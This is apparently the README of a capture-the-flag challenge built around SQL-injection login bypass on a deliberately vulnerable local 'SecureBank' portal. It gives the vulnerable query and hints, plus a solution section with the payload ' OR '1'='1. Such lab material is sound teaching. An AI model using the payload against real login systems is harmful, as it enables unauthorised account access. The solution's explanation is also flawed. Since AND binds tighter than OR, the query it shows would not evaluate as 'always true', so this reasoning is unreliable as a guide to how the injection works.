# Weasel SQL Injection Login - CTF Challenge

## Challenge Description

You've discovered an admin login portal for SecureBank. The authentication system uses SQL queries to verify credentials, but the developers made a critical mistake: they don't sanitize user input before inserting it into SQL queries.

**Objective:** Use SQL injection to bypass authentication and gain admin access without knowing valid credentials.

## Difficulty
Medium

## Category
Web Security - SQL Injection

## Challenge Info
- **Port:** 3403
- **URL:** http://localhost:3403

## Running the Challenge

### Docker (Recommended)
```bash
docker-compose up --build
```

### Manual
```bash
pip install -r requirements.txt
python app.py
```

## The Vulnerability

The vulnerable query:
```sql
SELECT * FROM users WHERE username='[INPUT]' AND password='[INPUT]'
```

Since user input is inserted directly without sanitization, you can manipulate the query logic.

## Solution

### Quick Win
- **Username:** `' OR '1'='1`
- **Password:** `anything`

This transforms the query into:
```sql
SELECT * FROM users WHERE username='' OR '1'='1' AND password='anything'
```

Since `'1'='1'` is always true, authentication is bypassed!

## Hints

<details>
<summary>Hint 1</summary>
Try adding a single quote (') to break the SQL syntax
</details>

<details>
<summary>Hint 2</summary>
Use OR to add a condition that's always true
</details>

<details>
<summary>Hint 3</summary>
Payload: ' OR '1'='1
</details>

## Flag Format
`42BCN{...}`

## Learning Objectives

- Understanding SQL injection vulnerabilities
- How to manipulate SQL query logic
- Authentication bypass techniques
- Importance of parameterized queries

## Tags
`web` `sqli` `sql-injection` `authentication-bypass` `medium` `owasp-top-10`
